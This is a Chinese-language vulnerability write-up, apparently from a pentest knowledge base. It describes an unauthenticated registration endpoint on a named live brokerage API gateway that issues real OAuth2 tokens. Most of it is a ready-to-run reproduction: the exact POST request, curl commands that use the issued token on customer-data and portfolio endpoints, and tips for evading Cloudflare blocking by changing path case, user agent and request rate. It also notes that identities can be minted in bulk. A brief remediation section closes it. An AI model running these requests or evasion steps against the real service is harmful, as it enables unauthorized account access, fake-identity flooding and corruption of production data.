# IOL Gateway 企业开户注册接口未鉴权签发 OAuth2 令牌

## 结论
`POST https://gateway-api.invertironline.com/business-account/register?api-version=1`
无需任何认证，仅用任意未注册邮箱 + 自设口令即返回 HTTP 200 与平台真实签发的
`access_token` / `refresh_token`（RS256，`typ=at+jwt`，`iss=IOLOauthServer`）。
该令牌被同一网关的鉴权链路**真实接受**：

| 请求 | 带 token | 不带 token |
|---|---|---|
| GET /Customer/personal-data?api-version=1 | 200 / 230B，返回本人邮箱（中间位脱敏） | 401 / 142B |
| GET /business-account/status?api-version=1 | 200 {"name":"","cuit":null,"representatives":[]} | — |
| GET /business-account/opening-state?api-version=1 | 200 {"nextStep":3,"previousStep":1} | — |
| GET /PortfolioSimplificado?api-version=1 | 200 | — |
| GET /portfolios/argentina?api-version=1 | 200 {"country":"ARG","positions":[],"valuation":0} | — |

## 前置条件
- 网关公网可达（本例 ASP.NET Core + Cloudflare 前置）。
- 零凭据、零 Cookie；只需一个**未被注册过**的邮箱。
- 本机有系统代理 / fake-ip 时必须 `curl --noproxy '*'`（或 `requests.trust_env=False`），
  否则代理错误页会造出假 200 / 假 401。
- 限速 ≥3s/请求；只做只读验证，不要推进后续开户步骤以免污染生产数据。

## 复现步骤

### 0) 定位接口（可选）
该网关 Swagger 未授权可读（另见 kb `iol-gateway-api-swagger-openapi-case-bypass-unauth`）：

```bash
curl -sk --noproxy '*' 'https://gateway-api.invertironline.com/Swagger/v1/Swagger.json' -o sw.json
grep -o '"[^"]*business-account[^"]*"' sw.json
```
注意 Cloudflare 只按小写 `swagger` 关键字拦，路径大小写写法会影响结果。

### 1) 匿名注册，直接取令牌

```http
POST /business-account/register?api-version=1 HTTP/1.1
Host: gateway-api.invertironline.com
Content-Type: application/json

{"email":"<未注册邮箱>","password":"<REDACTED>","origen":1,"version":1}
```

实测响应：`HTTP/1.1 200 OK`，1527B：

```json
{
  "access_token": "eyJhbGciOiJSUzI1NiIsInR5cCI6ImF0K2p3dCJ9...",
  "refresh_token": "eyJ...",
  "expires_in": 0,
  "token_type": "Bearer"
}
```

JWT payload 关键字段：

```json
{"sub":"<递增数字，实测 4486478>","consumer_type":"1","tiene_cuenta":"False","tiene_producto_api":"True","iss":"IOLOauthServer"}
```

判据：200 + 同时返回 access_token 与 refresh_token，且 `sub` 为顺序号
（说明匿名者可批量铸造身份，非个例）。

### 2) 证明令牌真实可用

```bash
TOK=<access_token>

# 2.1 个人数据（正例）
curl -sk --noproxy '*' -i 'https://gateway-api.invertironline.com/Customer/personal-data?api-version=1' \
  -H "Authorization: Bearer $TOK"
# 200 / 230B
# {"response":{"email":"qa***@example-openmail.cc","phone_verified":false},"status":200,"messages":["Consulta exitosa."]}

# 2.2 阴性对照（同一 URL，无 Authorization）
curl -sk --noproxy '*' -i 'https://gateway-api.invertironline.com/Customer/personal-data?api-version=1'
# 401 / 142B
# {"type":"https://httpstatuses.io/401","title":"Unauthorized"}

# 2.3 开户状态 / 组合数据
curl -sk --noproxy '*' 'https://gateway-api.invertironline.com/business-account/status?api-version=1'        -H "Authorization: Bearer $TOK"
curl -sk --noproxy '*' 'https://gateway-api.invertironline.com/business-account/opening-state?api-version=1' -H "Authorization: Bearer $TOK"
curl -sk --noproxy '*' 'https://gateway-api.invertironline.com/PortfolioSimplificado?api-version=1'          -H "Authorization: Bearer $TOK"
curl -sk --noproxy '*' 'https://gateway-api.invertironline.com/portfolios/argentina?api-version=1'           -H "Authorization: Bearer $TOK"
```

**判定成立的最小充分证据** = 1) 匿名注册 200 且响应内直接下发 token；
2) 带该 token 访问受保护端点 200 且回显与注册输入一致；
3) 同一端点不带 token 401。三者齐备才算成立。

## 影响
- 注册环节无邮箱所有权校验、无人机校验（验证码/滑块），可脚本化无限批量创建企业开户身份
  （`sub` 顺序递增），并向任意邮箱触发平台发信流程。
- 匿名者由此获得平台签发的真实会话，可访问开户状态、客户个人数据、组合查询等账户面接口，
  污染生产开户数据（空壳企业档案进入后台流程）。
- 若后台运营对开户申请做人工/自动审核并据此发信或建档，可被用于放量与社工前置。

## 失败/误报排查
- **403 + `Attention Required! | Cloudflare`（约 5.6KB 挑战页）**：边缘规则命中，
  不是端点不存在；换浏览器 UA、改路径大小写、降低频率后重试。
- **400 邮箱已存在**：同一邮箱只成功一次，换未注册邮箱。
- **200 但无 token 字段**：目标已补邮箱验证 / 人机校验，本链失效 → 记 negative。
- **全部 401**：确认 Authorization 头未被代理剥离、`api-version` 参数未漏；
  并确认请求真的到了源站（对比响应头有无 CDN 特征）。
- **假 200 / 假 401**：本机代理或 fake-ip 导致，必须 `--noproxy '*'` 复核。

## 处置建议（防守方）
1. 注册接口应要求邮箱验证码或至少 captcha，且 `email_verified` 前不签发可访问业务面的 token；
2. 新注册令牌应带低权限 scope，禁止直接访问 /Customer/*、/business-account/* 数据面；
3. 对 register 做来源 IP / 邮箱域 / 频率限流，并对顺序 sub 的批量注册做检测。

## 证据留档
原始报文：`out_reg.body`、`a_personal.body`、`n_base_personal.body`、`a_biz_status.body`、
`a_biz_open.body`、`x_gw_portfolios.body`（task#37 执行目录）。